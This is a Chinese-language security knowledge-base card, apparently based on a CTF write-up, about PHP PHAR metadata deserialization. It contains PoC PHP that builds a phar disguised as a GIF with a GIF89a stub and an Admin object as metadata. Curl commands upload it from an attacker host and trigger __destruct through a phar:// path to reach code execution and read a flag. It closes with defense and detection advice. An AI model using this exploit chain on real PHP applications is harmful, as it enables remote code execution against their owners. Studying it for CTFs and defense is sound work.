---
id: web-php-deserialization-phar-metadata-gif89a-stub-upload-file-get-contents-trigger
title: PHAR 元数据反序列化：setMetadata(new 触发类) 构造 phar、stub 写 GIF89a<?php __HALT_COMPILER(); ?> 过图片头检查，上传成 avatar.gif 后再用 phar:// 路径走 file_get_contents 触发反序列化 __destruct
type: scenario
domain: web
path: web/php/deserialization
technique: phar-metadata-gif89a-stub-upload-file-get-contents-trigger
tags:
- php
- phar
- deserialization
- metadata
- unserialize
- gif89a
- file-get-contents
- pop-chain
- upload
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1490
  verified_at: '2026-12-21T23:21:17+08:00'
  notes: 已对照原文源码与截图（PHP 序列化/反序列化源码片段、本地测试输出 PWN）核对：setMetadata 写 phar 时 php_var_serialize、phar_parse_metadata 内 php_var_unserialize 反序列化 metadata、GIF89a stub 过上传 6 字节头检查、file_get_contents($_GET[url]."/avatar.gif") 传 phar:// 触发 __destruct 的步骤与原文一致；已去除作者标识串并隐去 flag 文本。
url: /docs/web/php/deserialization/web-php-deserialization-phar-metadata-gif89a-stub-upload-file-get-contents-trigger/
draft: false
kb_aliases:
- PHAR 元数据反序列化
- phar metadata unserialize
- phar_parse_metadata 反序列化
- Phar::setMetadata 反序列化
- GIF89a stub phar 上传
- phar:// 触发 __destruct
- phar 0day
---

## 一句话结论

PHP 在解析 phar 归档时会对其 metadata 做反序列化（`phar_parse_metadata()` → `php_var_unserialize()`）：在本地（`phar.readonly=Off`）用 `(new Phar(...))->setMetadata(new 触发类())` 把对象序列化写进 manifest，stub 设为 `GIF89a<?php __HALT_COMPILER(); ?>` 以过上传点的「前 6 字节必须是 GIF89a」检查，另存为 `avatar.gif` 落到服务器；再让应用对 `phar://<该文件>` 调用 `file_get_contents` 等文件函数，phar 包装器解析归档时反序列化 metadata，触发对象 `__destruct`（原文 Admin::__destruct 里 eval 函数 + `$_GET["lucky"]()` 调 create_function 匿名函数拿到 flag）。

## 原理

- **phar 文件格式**：stub（一段 PHP 代码，以 `__HALT_COMPILER();` 结束）+ manifest（含每个文件的元信息与被序列化的 metadata）+ 文件内容。
- **写 phar 时序列化**：`setMetadata($var)` 把任意 PHP 变量存进 phar metadata；写归档时 PHP 源码里 `if (Z_TYPE(phar->metadata) != IS_UNDEF) { PHP_VAR_SERIALIZE_INIT(metadata_hash); php_var_serialize(&main_metadata_str, &phar->metadata, &metadata_hash); ... }` 将其序列化进 manifest。
- **读 phar 时反序列化**：`phar_parse_metadata(char **buffer, zval *metadata, uint32_t zip_metadata_len)` 中 `p = p_buf = estrndup(buffer, zip_metadata_len); PHP_VAR_UNSERIALIZE_INIT(var_hash); if (!php_var_unserialize(metadata, &p, p + zip_metadata_len, &var_hash)) { ... FAILURE; }` —— 即访问 phar 归档时就会把 metadata unserialize，若 metadata 里是对象则触发其魔术方法（原文附图：本地访问 `php_phar_metadata_unserialize.php` 即输出 PWN，验证 `__destruct` 被触发）。
- **触发点**：任何走 `phar://` 流包装器的文件操作（`file_get_contents`、`file_exists`、`is_dir`、`getimagesize` 等）都会解析该 phar 并反序列化 metadata。原文的 `file_get_contents($_GET["url"] . "/avatar.gif")` 既可传 http 地址拉远程 avatar.gif，也可传 `phar://...` 直接让同一函数去读已上传的 phar。
- **上传头校验绕过**：上传点 `if (substr($data, 0, 6) !== "GIF89a") die("Fuck off");` 只查前 6 字节；把 phar 的 stub 设为 `GIF89a<?php __HALT_COMPILER(); ?>`（`setStub`）再改名为 `avatar.gif` 即可通过，随后的 `file_put_contents($path."/avatar.gif", $data)` 把它存进沙箱。
- **为什么不是改 Cookie 反序列化**：`session-data` 带 `hash_hmac("sha1", $data, $SECRET)` 签名（hash_equals 校验），没有 $SECRET 伪造不了，所以改走「phar 解析触发 metadata 反序列化」这条路（原文原话：hash_hmac 没办法绕过，问题回到如何构造反序列化）。
- **版本**：phar 自 PHP 5.3.0 起内置（5.2~5.3 为 PECL 扩展）；本地构造 phar 需 php.ini `phar.readonly=Off`（否则抛 PharException）。

## 触发条件

- PHP（5/7）带 phar 扩展；无需 `phar.readonly` 在服务端（那只是本地构造 phar 的要求）。
- 应用存在把用户可控路径/URL 交给文件函数（`file_get_contents` / `file_exists` / `is_dir` 等）的点。
- 能先把 phar 文件放到服务器上（任意上传/写文件/远程 URL 拉取），且能触达其路径。
- 上传/落地点的文件头校验可被 phar stub 的前缀满足（如 GIF89a / 图片魔数）；目标是 GIF 之类的短魔数最理想。
- 应用里有可被 metadata 反序列化触发的魔术方法（POP 链：__destruct / __wakeup / __toString 等）。

## 利用步骤

1. 本地（`phar.readonly=Off`）生成伪装成 GIF 的 phar：

```php
<?php
class Admin { public $avatar = 'orz'; }
$p = new Phar(__DIR__ . '/avatar.phar', 0);
$p['file.php'] = 'test';
$p->setMetadata(new Admin());
$p->setStub('GIF89a<?php __HALT_COMPILER(); ?>');
rename(__DIR__ . '/avatar.phar', __DIR__ . '/avatar.gif');
```

2. 把 avatar.gif 传到目标服务器（原文：`m=upload&url=http://<attacker_host>/` → `file_get_contents` 拉远程 avatar.gif，GIF89a 检查通过后 `file_put_contents` 写进沙箱目录并得到合法 cookie session-data 的 hash 路径）。
3. 再次走同一上传入口，把 `url` 换成 `phar://<avatar.gif 所在路径>/`（拼上 `/avatar.gif` 正好指向已上传文件）：`file_get_contents` 走 phar 包装器解析归档 → metadata 反序列化 → `Admin::__destruct`。
4. `__destruct` 内的代码继续：`eval("function my_function_$random(){ global \$FLAG; \$FLAG(); }")` 后 `$_GET["lucky"]()` 调用 create_function 匿名函数（`lucky=%00lambda_1`，见关联卡），执行 `/read_flag` 拿到 flag。

## PoC

```php
// 1) 本地生成 GIF89a stub + metadata 反序列化的 phar
<?php
class Admin { public $avatar = 'orz'; }
$p = new Phar(__DIR__ . '/avatar.phar', 0);
$p['file.php'] = 'test';
$p->setMetadata(new Admin());
$p->setStub('GIF89a<?php __HALT_COMPILER(); ?>');
rename(__DIR__ . '/avatar.phar', __DIR__ . '/avatar.gif');
```

```text
# 2) 传到目标（拿到服务端签发的 session-data cookie）
curl --cookie-jar cookie 'http://target/entry.php'
curl -b cookie 'http://target/entry.php?m=upload&url=http://attacker/'
# 3) 用 phar:// 让 file_get_contents 触发 metadata 反序列化
curl -b cookie 'http://target/entry.php?m=upload&url=phar:///path/to/avatar_dir/&lucky=%00lambda_1'
```

- 原文结果（截图 06）：最后一条请求的响应中直接带回 flag（内容略）。
- 本地验证（截图 04）：`readfile('phar://./deser.phar')` 使 `setMetadata(new Hui())` 的 `__destruct` 输出 PWN；`Hui` 换成题目类即触发。

## 变体与关联

- 关联：[[web-php-deserialization-phar-read-uploaded-image-pop-chain]]（上传伪装 png 的 PHAR + file_get_contents(phar://) 触发 POP 链）。
- 关联：[[web-php-deserialization-phar-gif8-stub-inner-php-suffix-bypass]]（GIF8 stub + 内层 .php 后缀绕过）。
- 关联：[[web-php-rce-create-function-lambda-name-fresh-process-prefork]]（同篇下一步：`$_GET["lucky"]()` 调 create_function 匿名函数 `\x00lambda_1`）。
- 变体：不用上传、用 file_exists/is_dir/getimagesize 等任意 `phar://` 可达点触发；stub 前缀随目标文件头检查换（GIF89a / PNG 魔数 / `\xff\xd8\xff` 等）。
- 变体：若 metadata 反序列化目标类不可控，配合已有 POP 链（如 __wakeup→__toString→system）。

## 检测与防御

- 防御：用户可控路径传入文件函数前校验 scheme/协议白名单，禁止 `phar://`；不要直接对用户输入调用 file_get_contents/file_exists 等。
- 防御：上传点不要只查 6 字节魔数（要做真实文件类型解析/重编码）；服务端 PHP 升级到对 phar 元数据行为收紧的版本（PHP 8.0 起 phar 元数据默认不再自动反序列化——需显式 `getMetadata()` 才会，且 8.0 废弃了隐式反序列化）。
- 检测：请求参数里出现 `phar://`；上传文件中含 `__HALT_COMPILER` 的 phar manifest；本地生成 phar 的 `phar.readonly=Off` 可在审计环境用于确认。
